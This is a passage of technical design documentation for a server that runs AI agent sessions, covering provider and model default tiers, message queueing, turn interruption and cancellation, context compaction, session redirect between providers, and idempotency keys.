`default_provider_id` to NULL and keeps `default_model`
(`ON DELETE SET NULL`), so the create can say `the project's default
provider has been deleted`, and the project shows `default` as
`{"provider_id": null, "model": ...}` until it is set again or cleared.

**The install default (IMM-2728).** The Admin may set an install-wide default
provider and model (`install_settings`, migration 000046, one row; `GET` and
`PUT /api/v1/admin/provider-default`, `InstallProviders: Read` and `Patch`,
a pair or both null to clear). A create that leaves `provider_id` out takes
the first tier that has a default: the project's, else the organization's
(IMM-2730, below), else the install's. A tier whose default is
unset (no model) is skipped. A tier with a model and no provider has had its
provider deleted and is the refusal of that tier, never a fall through to the
next one and its different bill: `the project's default provider has been
deleted: ...`, `the organization's default provider has been deleted: pass
provider_id and model, or set a new organization default` or `the install's default provider has been deleted: pass
provider_id and model, or ask the Admin to set a new install default`. With
`model` only, that model runs on the provider of the tier that decided. A
refused install default is prefixed `the install's default ...` as the
project's is. The install default is read only when nothing nearer decides,
and an unreadable one is a 500. `GET .../providers` shows the same effective
`default` (the project's, else the organization's, else the install's, none when
the tier that decided has had its provider deleted). Install providers are in scope for every project: an unrestricted
project lists them with its organization's (`ListProviderChoices`), a
restricted one lists them in `allowed_providers` like any other (`PATCH`
accepts an install provider's id or name there and as the default),
`plan` reads them (`GetProviderForProject`: the project's organization or the
install, never another), and a provider named by name resolves to the
organization's before the install's. `projects.provider_organization_id` and
`project_providers.provider_organization_id` are derived from the chosen
provider on every write (`UpdateProject`, `AddProjectProvider`), so switching
a default between an install provider and an own-organization one, or
clearing it, is never refused by a stale id.

**The organization default (IMM-2730).** An organization may set a default
provider and model of its own (`organization_settings`, migration 000048, one
row per organization; `GET` and `PUT /api/v1/orgs/{orgID}/provider-default`,
`Providers: Read` and `Patch` in the organization, so a Provider Manager or an
Owner sets it and an Organization Manager only reads it; the install
organization is 404 as on every organization route). It is a pair, or both
null to clear it: a provider needs a model and a model needs a provider (a
half pair is 422). The provider is one of the organization or of the install;
another organization's, one that does not exist and a model the provider
does not allow are 422, the first two with the one answer `provider_id names
no provider of this organization or of the install`. The table holds the same
rules (a CHECK for the pair, a key on `(default_provider_id,
provider_organization_id)` with `ON DELETE SET NULL (default_provider_id)`, and
a CHECK that `provider_organization_id` is the organization's or the
install's), and `SetOrganizationDefault` derives that column from the
provider on every write. A create takes the order explicit, project,
organization, install: the organization's is read only when the project has no
default of its own and the install's only when the organization has none (a
row with no model is none). An organization whose default provider was deleted
refuses (`the organization's default provider has been deleted`) and does not
fall through to the install's; a refused one is prefixed `the organization's
default ...`; an unreadable one is a 500. `GET .../providers` shows the same
effective `default`. It is a side table rather than two columns on
`organizations` because every organization query returns that table's whole
column list, so new columns would change the row type of each. Overriding only
the model of an inherited provider is not planned.

**Tiers in the UI (IMM-2731).** `GET .../providers` marks each provider with
a `tier` (`organization` for one of the project's organization, `install` for
one the Admin registered) and names the tier that decided the default in
`default_source` (`subscription` when the caller's own default subscription decides, IMM-2959, `docs/subscriptions.md`; else `project`, `organization`, `install`, or null when none has
one). `default_source` comes from `decidingTier`, the same function
`createChoice` uses over the same reads (`tierDefaults`), so it cannot drift
from what a create does; it stays set when `default` is null because that
tier's provider was deleted or is no longer allowed. The organization reads
the install providers it inherits at `GET /api/v1/orgs/{orgID}/inherited-providers`
(`Providers: Read`): id, name, `allowed_models`, `concurrency_limit` and
`run_cap_seconds`, never a kind, base URL or credential. The organization's
Providers tab lists them beside its own and picks its default from both; the
project's Default section says where the effective default comes from.

PATCH checks the default against what the project may use after the same
request's `allowed_providers` (`defaultUsable`, with the provider read
`FOR SHARE`): a provider that does not exist and one outside
`allowed_providers` get the one answer `default.provider_id names no
provider this project may use`, and only a provider the project may use
reaches the model check. A PATCH that sends `allowed_providers` but not
`default` is refused (`allowed_providers would no longer allow the
project's default ...`) only when it is what strands the default: the
default was usable under the project's old `allowed_providers` and is not
under the new one (`defaultStranded`). Such a narrowing has to change or
clear the default in the same request. A default that was already unusable
(its provider's own `allowed_models` narrowed since, or its provider
deleted) does not block a PATCH of `allowed_providers`, so widening or
adding an unrelated provider still goes through. Setting a default needs only
the route's `Projects: Patch`, not `Providers: Read`: it can name only a
provider the project may already use, which the providers list below shows
anyone who can start a session there. A provider PATCH that narrows
its own `allowed_models` is not checked against defaults; the create
refuses such a default as above, and the providers list stops marking it.

**Providers.** `GET .../providers` (`SessionAPI.ListProviders`,
`server/projectchoices.go`) answers `{providers, default}`. Each provider is
`{id, name, accepts_temperature, models}` and nothing else (no kind, base
URL or credential; the query, `ListProviderChoices`, does not read the
credential). `accepts_temperature` (IMM-2403) is whether a session on
the provider with the default `claude-agent-sdk` harness takes a temperature,
false for an `anthropic_api_key` provider and any kind outside
`temperatureRanges`. It comes from `acceptsTemperature` in
`server/temperature.go`, the same function `checkTemperature` enforces, so a
client can disable the temperature field without being told the kind; the
range (0 to 2) and the harness rule on a non-default harness stay with the 422.
Nothing in it is null-as-wildcard, so a client never has to know whether
the project is restricted: an unrestricted project lists every provider,
and `models` is always a list. It is the provider's own `allowed_models`
narrowed by the project's entry: in the order of the project's entry when
that entry lists models, and otherwise in the provider's own order. The
list is what the project is allowed to use, not a check that each provider
is set up: it applies none of the planner's configuration checks (a credential,
a base URL), so a listed provider that is misconfigured can still fail at
create. The `default` it shows always has a `provider_id`, one of
`providers`. The server stores
no model list for a provider whose `allowed_models` is not set, so where
neither level limits the models (that provider, listed by the project with
`models` null or by an unrestricted project), `models` is the list the
provider's upstream serves (IMM-2188: `ProviderAPI.ListedModels`, the same
fetch as `GET /api/v1/orgs/{orgID}/providers/{providerID}/models`, with the server-held base URL
and credential; all such providers asked at once, each bounded at 5s; a
success cached for a minute and a failure for 15s, either until the
provider is patched or deleted; concurrent cold fetches of one provider
shared). `models` is always exactly what may be used: a create, by name
or through the default, and a PATCH that sets the default refuse a model
the upstream does not list (422), and answer 503 when it cannot be listed
right now (`checkListedModel`), so `models` is then `[]`. A resume, and a
PATCH that changes only `allowed_providers`, pick no model and do not ask.
A provider the project may use no model of (none in common, or a stored
list that does not decode) is left out entirely, so an empty `models` means
only that the upstream could not be listed, a restricted project's list names nothing outside its
`allowed_providers`, and an empty `providers` means the project can use
none. `projectChoices` decides as `db.ProjectModelAllowed` does, and
`TestProjectChoicesAgreeWithTheGate` checks the two agree over every
combination of provider list, project entry and model it builds, including
that an empty list appears exactly when the gate allows every model.
`default` is the project's default only while it is still usable (its
provider listed and its model in that provider's list, or any model when
the list is empty), otherwise null. The permission is `AgentConversations:
Create`, so both token roles may call it in their own project, and on
another project a token gets the same 403 as on one that does not exist.

**Messages.** A follow-up sent while a turn is in flight (the first
message's included) is accepted with 202, sent to the agent at once, and
queued until the agent takes it in; see *The message queue* below. To an `idle` or `interrupted` session no
longer in flight here it resumes it (above) and answers 202; to a `stopped`
or `failed` one it answers 409, as it does for every message to a
single-reply session (IMM-2222). A prompt the harness could not take fails the
session and answers 502.

**The message queue** (IMM-2017, IMM-2209). Every message is recorded when
the server accepts it: its row is stored at once, numbered in arrival order,
with `sent_at` the time it was accepted, and it is `queued: true` until the
agent takes it in. The runner sends messages in order, each with a slot of
its provider's (`server/providerslots.go`): the session takes one for
its first open turn and holds it until no message it sent is still open, and
every message accepted meanwhile goes to the harness at once, on that slot,
as the Claude CLI takes a message typed while it works. The harness then
does what the Claude CLI does: it folds the message into the running turn
between tool rounds, or runs it as the next turn when it arrived after the
last tool round. Some messages are never folded and wait in the harness
until the turns before them are over: one that needs another reply format
(a different `output_schema`), one with a different `temperature`, a fresh
one and the first plain one after it (*Fresh turns*), and one with
attachments, which the server holds back too (*Attachments*) (see
[harness-contract.md](harness-contract.md)). When the agent takes a
message in, the harness says so (`PromptConsumed`, stored with kind
`prompt_consumed`): the message is no longer queued, and its `consumed_at`
is stored. A harness that does not advertise `prompt_consumed` takes a
message in when its turn starts. A provider's `concurrency_limit` is how many slots it has, across every
session on this server (null: unlimited): one set
of slots, owned by the provider API, is shared by the planner and sessions.
Waiters are granted slots first come, first served. Each turn reads the
provider's current limit, so an edit applies from the next turn, and an edit
through `PATCH /api/v1/providers/{id}` (or `PATCH /api/v1/orgs/{orgID}/providers/{providerID}`) applies to the waiting line at once
(a raised limit lets waiters go). If the read fails, the limit at launch
applies, but only to a line nobody else is on, so a stale limit never
overrides a fresher one.

**Process next** (IMM-2025, migration 000002). `POST /api/v1/projects/{projectID}/sessions/{sessionID}/messages/{n}/process-next`
(permission `Requests: Patch` in the project, which Contributor and above
hold) puts a queued message at the top of the queue, behind anything the
agent already works on. It moves it in both queues. In its session, the
run sends the unsent message with the highest `session_messages.priority`
first, ties by `n`; a move gives the message one more than the highest
priority among the unsent ones and stores it, so a resume sends in the same
order. When the session waits for a slot under its provider's
`concurrency_limit`, its wait moves to the front of that provider's line
(`providerSlot.promote`), so it is the next granted, ahead of sessions
that asked earlier. A message already first changes nothing and answers the
same (the wait still moves up). The answer is `200` with `{message}`.
`404`: no such message in the project's session, or the caller may not
reach it (the own-only check, see below). `409`: the message is not queued
(the agent took it in, or it was never sent), the harness already holds it (a
message sent while a slot is held goes to the harness at once and cannot be
taken back, so only a message still waiting on the server moves), the
session ended, or its run is on another server (the queue is in
memory there). A session left `idle` or `interrupted` with queued
messages, which waits to resume, is changed in the store alone
(`PrioritizeSessionMessage`, fenced against the resume's claim). The
`GET /api/v1/requests` lists the effect (the order of a provider's queue, docs/request-queue.md) and says per request whether the caller may do this (`can_process_next`, `can_redirect`). The
handler is in `server/requestpatch.go`; `requestPatchable` is the one place
an own variant of `Requests` (IMM-2024) adds its check, with a route
permission naming it beside `Patch`.

**Cancel a queued message** (IMM-2786).
`POST /api/v1/projects/{projectID}/sessions/{sessionID}/messages/{n}/cancel`
(permission `Requests: Patch`, the same own variant and 404 as process next, handler `CancelQueued` in
`server/requestpatch.go`, run side `sessionRun.cancelQueued` in `server/sessionrun.go`) cancels one message that
is `queued` and **not yet sent to the harness** (waiting for a provider slot, held for attachments, or stored
in a session that waits to resume). **The row is kept, not deleted**: it is settled as failed with `failure`
`cancelled` and the error `cancelled before it was sent`, as a message cut by cancel turn is, so the history,
the numbering (`n`) and the other messages' places stay and nothing is ever sent for it. That is also what
the session's own end does to a message it never sent (it is unqueued, never lost), and the status stays
simple: `queued` is true or the message is settled. Answers the message. No migration: `failure` already
allows `cancelled`. 409 (nothing changed): the message is not queued (taken in, cancelled before, or never
sent, so a repeat is 409), the harness already holds it (the protocol cannot take a sent message back; once the
agent runs it, cancel turn is the tool), the session ended or its run is on another server, a send now is
cutting the turn, or the session is single-reply (it cannot drop its only message; stop it). The run
(`cancelKick`) then gives back what nothing needs: a wait for a provider slot is withdrawn so the line moves
on, and the session goes idle when nothing else is open or unsent. A session still waiting for its provider
slot to **launch** its harness keeps its place and launches an idle harness, which then goes idle. A
session no run holds is changed in the store alone (`CancelQueuedSessionMessage`, fenced against the resume's
claim like process next's). The `can_cancel` flag of `GET /api/v1/requests` follows process next's permission
walk but stays true for the request already next (process next would change nothing there), and is false for
a single-reply session and while a send now is cutting the turn. The call is logged with who cancelled
(`queued request cancelled`), as the other request actions are (none writes an audit row).

**Send now** (IMM-2026; part a is `InterruptTurn`, `sessioninterrupt.go`, migration 000004).
`POST /api/v1/projects/{projectID}/sessions/{sessionID}/messages/{n}/send-now`
(permission `Requests: Patch`, the same own variant and 404 as process next, handler `SendNow` beside
`ProcessNext` in `server/requestpatch.go`, run side in `server/sessionsendnow.go`) takes a queued message
in at once by cutting the turn it waits for. A message that waits for the turn running is either **held by the
server** (it has attachments, which are never folded into a running turn) or **already sent to the harness and
not yet taken in by the agent** (`queued` and sent). With **no turn running** send now is process next (front
of the session's queue and of its provider's slot line; no other session is touched). With a **turn
running** on a run this server holds:

1. A server-held `n` is raised above every other server-held message. The run stops handing messages to the
   harness (`interrupting`, so nothing is folded into the turn being cut) and `InterruptTurn` goes to the
   harness.
2. The harness completes the turn, and every message the agent had taken into it, as failed
   `turn_interrupted`. They are **not requeued and nothing is copied**: the turn's partial work stays in the
   session's history, so the agent sees what it had done, and the failed rows stay as the record.
3. Messages the harness holds survive the interrupt (the public SDK `interrupt()` has no `cancel_queued`; the
   CLI starts the next queued turn at once) and the agent takes them in next **in the order they were sent**.
   Send now does not reorder what the harness holds: sending the second of two held messages now still runs
   the first before it; several waiting messages may be taken in together.
4. A server-held `n` goes to the harness at once, when the cut turn's completion arrives: the run keeps the
   provider slot the cut turn held (`slotHandoff`) instead of going to the back of the provider's line, and
   `n` is folded into the next turn or runs after it. A message with attachments still waits until no turn is
   open (the harness may already be running a held message's turn).

`interrupting` has no timeout of its own: a completion of the turn (cut or not) lifts it, and a run that ends
(harness death, stop, run cap, lost harness) takes it along. While it is set process next answers 409, a second
send now answers 409, and `can_process_next` and `can_send_now` are false for the session's other
requests. If the interrupt call errors after the frame may have reached the harness the hold stays armed (the
call answers the error; the turn's completion still lifts it and sends what waits); only a refusal before
anything was sent disarms it.

404 when the message is unknown, and for a caller with only `Requests: PatchOwn` when a message the cut would
fail (the running request and anything folded into it) is another sender's (redirect's own-only rule); a
`Requests: Patch` holder is unaffected. 409 (nothing interrupted, nothing changed): the harness's Hello did not
advertise `interrupt_turn` (no silent fallback), another interrupt is in progress, the agent has not started a
turn yet, plus process next's 409s (not queued, session ended, run on another server). If the turn ends by
itself before the harness hears the interrupt, nothing is cut and the waiting message goes next.
`GET /api/v1/requests` says per request whether it can be done (`can_send_now`) and whether it would stop a
turn (`will_interrupt`, docs/request-queue.md).

**Cancel turn** (IMM-2452; the control is the Stop button of the composer row since IMM-2578). `POST /api/v1/projects/{projectID}/sessions/{sessionID}/cancel-turn`
(permission `AgentMessages: Create`, the verb Stop uses, with the session's own-only rule by creator;
handler and run side in `server/sessioncancelturn.go`) cuts the turn the agent is running short with
`InterruptTurn`, and keeps the session and its harness up. It is send now's cut with no message to send in
its place: the run arms the same `interrupting` hold, so nothing more goes to the harness until the cut turn has
completed, and the harness completes the turn, and every message the agent had taken into it, as failed
`TURN_INTERRUPTED`. The run stores those completions as `TURN_FAILURE_CANCELLED` with
`TurnCompleted.cancellation` (`by`, the caller's subject or `token:<name>`, and `at`, when the cancel was
accepted), so the event log says who cancelled the turn and when, and the messages as failure `cancelled`
(migration 000007), so the UI shows the turn as cancelled rather than failed. A completion that is not
`TURN_INTERRUPTED` (the turn finished or failed before the harness heard) is stored as it came; a cancellation a
harness sends itself is dropped. The cut messages are not requeued, and the turn's work stays in the session's
history.

**What is queued behind the turn is kept and runs next**, in the order it was sent. The protocol cannot take back
a message the harness holds (the `InterruptTurn` comment in `harness.proto`; the Claude CLI keeps queued prompts
through `Query.interrupt()`), and holding back only the messages the server holds (those with attachments)
would run the queue out of order, so they go too. The session therefore goes idle at once only when
nothing was queued; otherwise it goes idle when the queue has run, and stopping the session is the way
to drop the queue. Dropping held messages on a cancel would need a protocol change (an `InterruptTurn` that
also cancels what the harness holds) and a harness able to honour it.

`turn_id` (optional) names the turn to cancel; when it is not the running turn the answer is 409, so a repeated
press cannot cancel the turn that started after the first press's. A repeat while the cut is pending answers the
first cancel's record (202) and sends nothing. 409 also when no turn is running (idle, or the turn ended before
the cancel reached it), a message is with the harness but its turn has not started, a send now is cutting the
turn, the session is ending, or its run is on another server. 501 when the harness's Hello did not
advertise `interrupt_turn` (no fallback: an older harness would ignore the request and run the turn on, and
stopping the harness instead is what Stop is for). The session view shows a Stop button at the start of the composer row while a turn runs (IMM-2578,
`sessions/StopTurn.svelte`; it was a "Cancel" link above the message box before, IMM-2491); its accessible name
is "Stop", and its title says the session goes idle once any queued messages have run. The UI client's `cancelTurn`
(`ui/src/lib/api/index.ts`) also backs the Activity bulk menu's Cancel turn (IMM-2451, docs/activity.md).

**Context fill and compact** (IMM-2455). A harness that advertises `context_usage_events` sends a
`ContextUsage { used_tokens, window_tokens, estimated, model }` event after each turn of the root agent and after
each compaction. It is stored like every event, as kind `context_usage`, so it is on the event pages and the event
stream. The session read carries the latest one as `context: {used_tokens, window_tokens, fraction,
estimated, model, measured_at}`: the run's own while it is in flight on this server, otherwise the newest stored one
(`LatestSessionContextUsage`, served by migration 000008's partial index on `session_events` (renamed in 000032) `(session_id,
seq DESC) WHERE kind = 'context_usage'`), so an idle, resumed or ended session still shows its last reading.
`fraction` is `used_tokens / window_tokens` (0 when the window is 0, above 1 when over it), and `measured_at` is when
the server received it. The field is on the read only, not the list, and absent when no reading was ever received.
The reading lags a turn that is running, since the harness reads it between turns.

**The number is an estimate.** The Claude harness reads it with the Agent SDK's `Query.getContextUsage({ detail:
'summary' })` (`SDKControlGetContextUsageResponse`): `used_tokens` is its `totalTokens`, documented as "Estimated
tokens in use" and answered from the last response's usage plus local estimates, with no token-counting API call,
and `window_tokens` is its `rawMaxTokens`, the window the SDK measures against. That is the model's window, or the
smaller window the SDK compacts at (for example 200,000 on a 1M-token model), so `fraction` near 1 means a
compaction is near. `estimated` is always true for this harness.

`POST /api/v1/projects/{projectID}/sessions/{sessionID}/compact` (permission `AgentMessages: Create`,
the verb sending a message uses, with the session's own-only rule by creator; handler and run side in
`server/sessioncompact.go`) asks the harness to compact the agent's context now, as a person typing `/compact`
would. It sends `CompactContext { request_id }`, and answers 202 with `request_id`, `requested_by` (the caller's
subject or `token:<name>`) and `requested_at`. The harness answers with `Compaction` events carrying that
`request_id` and `COMPACTION_TRIGGER_MANUAL`: a `STARTED`, then exactly one `FINISHED`, which carries `error` when
the compaction failed or the harness refused it (the context is then as it was). A `context_usage` event after it,
and the session read's `context`, show the new fill. While it runs the read says `compacting: true`.

**Only while idle; not queued.** The compaction is accepted only when no turn is open, no message is with the
harness or waiting, and no send now or cancel is cutting a turn; otherwise the answer is 409 and the caller tries
again once the session is idle. It is not queued behind the running turn because the harness compacts only
between turns, and a compaction waiting behind queued messages would need its own place in the stored queue to
survive a resume, which no caller could see or cancel. While it runs, a message sent is accepted and waits, as
behind a send now's cut, and goes once the `FINISHED` with the request's id arrives. The hold has a deadline of its own, 11 minutes (`defaultCompactDeadline`, a little past the
Claude harness's 10-minute bound so the harness answers first): the send only queues the frame, which a replaced
stream can lose, so past the deadline the run stores a `FINISHED` for the request itself, with `error` starting "no
answer from the harness", lifts the hold and sends what waited on the slot it held. A late `FINISHED` of the harness
after that is stored and changes nothing. A repeat while one is pending answers the first request (202) and sends nothing. 409 also
when the harness has not said Hello yet, is not running (it went idle and was stopped: send a message first, which
resumes it), the session is ending, or its run is on another server. 501 when the harness's Hello did not
advertise `compact_context`; unattended sessions never do, because the harness gives an unattended prompt to
the model as is and runs no slash command. The session view shows the fill in the status row under the message box
("21%" with a meter, IMM-2490); tapping it opens a Context dialog (IMM-2491, `sessions/ContextDialog.svelte`)
with the token count and Compact context, disabled with the reason (`compactBlocker`) unless the agent is up and
idle, and disabled while a compact is being sent; a refusal shows in the dialog. The UI
client is `compactSession` (`ui/src/lib/api/index.ts`).

Known limits: the compaction does not take a provider slot of its own (it holds the slot only when a message waits
behind it); and which frames the Claude CLI sends for `/compact` is not verified against a live CLI (no live model
is run in tests), so the harness ends the request on the first of a result, the session going idle after running,
the query ending, or a 10-minute bound (harnesses/claude/README.md, *Compacting on request*).

**Redirect** (IMM-2027). `POST /api/v1/projects/{projectID}/sessions/{sessionID}/messages/{n}/redirect`
with `{provider_id?, model?}` (at least one; permission `Requests: Patch`,
with the same own variant and 404 as process next) moves a queued request to
another provider and/or model. A session's provider and model belong to
the session (`sessions.provider_id`, `provider_name`, `model`,
fixed at create), so this switches the **whole session**, every queued
message of it included, effective from its next turn. `model` alone keeps
the session's provider; `provider_id` (an id or a name) needs `model`,
as a create does. The choice is checked as a create's is (`checkChoice`:
the provider reference, `providerListed`, the plan, `allowed` with the
project's `allowed_providers` and models, and the provider's upstream model
list), so a choice outside the project is `422`, as is a queued message with
a `temperature` the new provider refuses (naming the message).

*Allowed only while no turn of the session is running* (the owner's
decision): the request being moved is queued, not taken in, and the agent has
no open turn. In practice that is a session waiting for a slot under
its provider's `concurrency_limit`, or one that ended `idle` or
`interrupted` and waits to resume. `409`, with the reason in the text: the
message is not queued, a turn is running (a message already sent to the
harness counts), the harness is still starting (no Hello yet), the
session ended or its run is on another server, or it changed
meanwhile (try again). A redirect to the choice the session already has
changes nothing, relaunches nothing and is not logged as a redirect, but it
first passes the same request-level checks as a real one (the run's state, the
message queued and the caller's, and for an own-only caller every queued
message of the session theirs), so it answers `200` exactly where
`can_redirect` is true and otherwise the refusal a real redirect would give.
`422` is for a body with neither `provider_id` nor `model`, or a choice the
project may not use or whose temperature check fails. The answer is `{message, provider_id, provider_name, model}`.

*How the switch takes effect.* A resume reads the session row for its
provider, model and harness (`resume` in `server/sessions.go`), and the
harness learns them only from its launch environment (`LabEnv`), so the row
is the single place the choice lives. Redirect changes the row
(`RedirectSession`, fenced on the generation the caller read, so a
resume that claimed the row meanwhile is not overwritten):

- A session no run holds here (idle or interrupted): `beginResume`
  keeps a resume from reading the row between the check and the write, the
  row is changed, and an automatic resume is asked for again
  (`resumeLater`), since one turned away meanwhile settles as busy. The
  resume then launches on the new choice.
- A live run that waits for a slot: `holdRedirect` checks and stops the run
  from sending (`closing`, so the message cannot reach the old harness after
  the check), the row is changed, then `endForRedirect` ends the run between
  turns (final status `idle`, queued
  messages kept). `finish` then resumes it to send them, from the changed
  row. A failed row write still ends the run, which resumes on its old
  choice: nothing is lost.

*Slot lines.* The run's provider slot is released when it ends (a waiting
slot leaves its line), and the relaunched run joins the line of the new
provider (`providerSlots.acquire` with the new provider id), so it can be
sent at once if that provider has room.

*History.* Every launch gets `HUDDLE_SESSION_ID`, the session id, and
the Claude harness resumes the SDK transcript on the project's sessions
volume, keyed by working directory only (`harnesses/claude/src/session.ts`).
Neither model, provider kind nor base URL is part of that key, so the agent
keeps its history across a switch. Read statically from the code and
`sdk.d.ts` (a mid-session model switch is a first-class SDK event) and from
the bundled CLI, which strips thinking blocks and retries when a provider
rejects another's signatures; not exercised against a live model. A target
with a smaller context window than the history may need compaction. A queued
message's attachments are delivered by the new model's input support (*What a model takes*)
at send time, as for any resume.

*Authorization.* Redirect moves every queued message of the session,
so a caller who holds only `Requests: PatchOwn` may use it only when every
queued message of the session is its own; otherwise `404`, as process
next answers for a request it may not reach (the other's message is not
confirmed). Holders of `Requests: Patch` are unaffected. A user's stop in
the short window between the checks and the row write still wins: the run
ends `stopped`, not `idle`, and nothing resumes it.

The handler is `SessionAPI.Redirect` in `server/requestpatch.go`.

- **While it waits** the session is `queued` (IMM-2413) and its message reads
  `queued: true`, whether it waits for a slot or for the agent to pick it
  up. Nothing stops the harness for idleness while a message is queued or open.
- **A folded message shares its turn.** It completes with the turn it was
  folded into, under that turn's `turn_id`, with that turn's `reply` and,
  for a structured turn, its one `structured_output`: one answer for every
  message the turn took in. The turn counts once in the summary's `turns`,
  and `wall_time_ms` counts the time messages overlap once. A folded
  structured message gets only the checks of the message whose turn it
  joined: the harness checks that turn's reply against that message's
  schema patterns, never the folded one's.
- **Waiting is between turns.** A session whose messages only wait (no
  sent message's turn is open) loses nothing if its harness goes: a lost
  harness or a server shutdown leaves it `idle`,
  resumable, never `failed`. Only a turn that is really open makes an ending
  mid-turn (`failed`, or `interrupted` on a shutdown).
- **A queued message never expires.** When the harness stops between turns
  (a lost harness), or on a server shutdown or a newer
  launch, a message the agent never took in stays queued, with no turn and
  no error, though the harness fails it as it stops. That holds for a
  message never sent to the harness, and for one sent that the agent had not
  read; a message whose turn had started is never kept queued, so it never
  runs twice. When the harness ends on its own between turns, only a
  message never sent to it stays queued: one it held and failed as it ended
  completes failed. A session left `idle` or `interrupted` with queued
  messages is resumed on its own once its run has ended, and a server
  starting resumes every such session
  (`ListSessionsWithQueuedMessages`), at most 4 at once, each holding
  its place until its harness says Hello, or until it is waiting in its
  provider's line for the slot it launches on (IMM-2438). A resumed harness has the
  runtime's start deadline (`HUDDLE_RUNTIME_KUBERNETES_START_DEADLINE`, 2m
  by default) plus one minute to say Hello, 3 minutes by default, so a pod
  the driver still lets start is never stopped for a missing Hello; past
  that it is stopped and counts as a launch that ended before Hello. A
  resume refused for now (the
  server cannot launch yet, a harness of the session is still running,
  as during a rolling deploy, a store error) is tried again after 1s,
  doubling up to once a minute, for as long as the server runs; so is a
  launch whose harness ended before Hello, but only 10 times in a row, after
  which the next message or server start tries again. A refusal that will
  not change (the provider deleted, the model no longer allowed, the project
  gone) gives the queued messages up: they are unqueued, read as never sent,
  and the summary's errors say why. A resume sends queued messages first, in
  order, under their own numbers, then its own message, if any.
- **A stop's failure says who stopped it.** A turn a stop cut off completes
  failed with `failure` `stopped` when a person stopped the session, or
  `interrupted` when the server ended the harness itself (a shutdown or its
  provider's run cap; a lost harness sends no completion, so its turn never
  completes, and a shutdown between turns only stops a harness that is waiting),
  so a client can tell a
  restart from a real failure. The message is not run again: it was already
  taken in.
- **Only a person or an error leaves a message unsent.** A session a
  person stopped, or one that failed (a lost harness or the provider's run
  cap mid-turn, the harness dying, a cancel), never sends what the agent had not taken in. The harness
  fails each such message (it reads completed, failed, with no turn), the
  summary's errors say how many were not sent, and the rows are unqueued, so
  `queued` reads false. The UI shows a message that never reached the
  harness as "not sent".
- **`turn_id` is stored when the turn starts** (the harness's `TurnStarted`),
  not when it completes. So on a session no longer in flight, a message
  with no `completed_at` and an empty `turn_id` never reached the agent
  ("not sent"), while one with a `turn_id` was cut off mid-turn
  ("interrupted"). A message sent whose harness died before `TurnStarted`
  also reads "not sent". Turn ids are unique within the session across
  resumes (IMM-2209) and opaque: never parse them.
- **`consumed_at`** is when the agent took the message in: just before the
  turn that answers it, or mid-turn for a folded message, which is where the
  UI places it in the stream (and where its queued mark clears). `sent_at`
  stays when the server accepted it.
- **During a resume.** A message that arrives while another request is
  resuming the session on this server waits for the resume to register
  its run, then goes after the resume's message (202). One that finds the
  session `running` on another server answers 409.
- **Time.** `wall_time_ms` counts each sent message from when it was accepted
  (or the launch started, for one a resume sends), so a message that waited
  for a slot includes that time; where messages overlap, as a folded one
  does with its turn, the time is counted once.
- **Scope.** The slots live in the API process. The API runs as one replica
  (`charts/huddle/templates/api.yaml`), so the limit is per provider; during a rollout an
  old and a new API may briefly each run turns. See
- **Agent questions** (IMM-2015/2016) are not messages: an answer goes to a
  turn that is still open, so it must not queue behind it (see *Agent
  questions* below).

**Idempotency keys** (IMM-2218, `server/sessionidempotency.go`,
migration 000027). Create and `POST .../messages` take an optional
`idempotency_key`, so a caller that may send one request twice (a pipeline
with at-least-once delivery that crashed after the send was accepted but
before it recorded the answer) gets the first send's answer the second
time instead of a second session, turn and bill.

- **The key.** 1 to 255 printable ASCII characters with no space (bytes
  `0x21` to `0x7E`, so no NUL or control character), checked by the body's
  schema (422 at `body.idempotency_key`). It is unique **in the project**
  **per creator** for a create and **in the session** for a
  follow-up, so one key can name a create and, separately, a follow-up of
  each session, and two callers' creates never share a key.
- **A repeat** with the same key and the same request answers what the
  first send answered: the same session id and prompt id, with the
  same status code (201 or 202) and `replayed: true` (absent otherwise).
  Nothing is created, stored, sent or launched. `WaitForReply` and `Watch`
  on the prompt id work as for the original, since it is the original.
- **As it is now, not as accepted.** A repeat answers the message (and for
  a create, the session) as it is at the time of the repeat: a
  message whose turn has completed comes back with `completed_at`, `reply`
  and `queued: false`, not with the `queued: true` it was first answered
  with. This was chosen over replaying the first answer byte for byte
  because the first answer's `queued` and status would be stale, and a
  caller acting on them (waiting for a turn that has already completed, or
  resuming a session that has since stopped) would be misled; the
  ids, which are what a caller waits on, are identical either way. After
  IMM-2209, `queued` on a repeat likewise means what it means on a read:
  whether the agent has taken the message in yet.
- **Whatever happened since.** The repeat is answered before the checks a
  new message meets: a create's repeat answers even if the provider has
  been deleted or the model is no longer allowed, and a follow-up's
  answers even once the session has ended (`stopped`, `failed`, idle
  or interrupted), not the 409 a new message to an ended session
  gets. A single-reply session's first message is its create, so a
  repeat of that create after the session stopped answers it with
  its reply, not the single-reply 409 (every follow-up to such a
  session is still 409, keyed or not, since none can have been
  accepted). An unattended session's repeat is answered the same way.
- **The same request** means the same SHA-256 hash
  (`createDigest`, `messageDigest`): a version, then each field as its name
  and value, each length-prefixed. A create's covers the sender
  (`created_by`), `message` exactly as sent, `harness` with its default
  applied, `provider_id` and `model` as sent (before the project's default
  fills them, so leaving them out and naming the default are different
  requests), `title` as sent (before trimming), `single_reply`,
  `unattended`, `output_schema`, `temperature` and `attachments`. A
  follow-up's covers the session, the sender, `message`,
  `output_schema`, `temperature`, `fresh` (IMM-2221; added only when true,
  so a hash stored before it existed matches a repeat that is not fresh)
  and `attachments`.
  The schema is canonical: its JSON re-encoded with object keys sorted and
  no insignificant space, numbers as written, so key order and spacing do
  not matter but `1` and `1.0` do; absent and `null` are the same. A
  temperature is the shortest decimal that reads back as the same number
  (`-0` as `0`), and is left out of the hash when not sent. The key itself
  is not in the hash. The hash is stored with the key and compared as
  stored: it is never recomputed from the stored row.
- **The hash contract for later fields.** A new request field joins the
  hash under its own name, in a canonical form of its own, and is **left
  out entirely when it is not sent** (absent, null or empty). So every
  hash stored before the field existed still matches a repeat that does
  not send it, and a repeat that does is a different request;
  `TestRequestHashStable` pins three hashes (a create, a message, and a
  message with attachments) so that a change breaking this fails. Since the hash is compared as stored, a field the stored row does
  not keep still counts. **Attachments** (IMM-2220) join it this way
  (`requestDigest.attachments`, taking `hashAttachment`s): nothing when a
  message has none; otherwise their count, then for each, in order, its
  URL without its query string or fragment and with the scheme and host
  lowercased, its `media_type` and its `name`, all as sent. The query
  string is left out because a presigned URL's signature is a credential
  and changes on every retry; the bytes are not hashed because the
  repeat is answered before anything is fetched. So a retry that
  re-signs its URLs replays, and one that changes, reorders, adds or drops
  an attachment is a 422. The key is looked up before the attachments are
  checked or fetched, so a repeat fetches nothing and still replays once
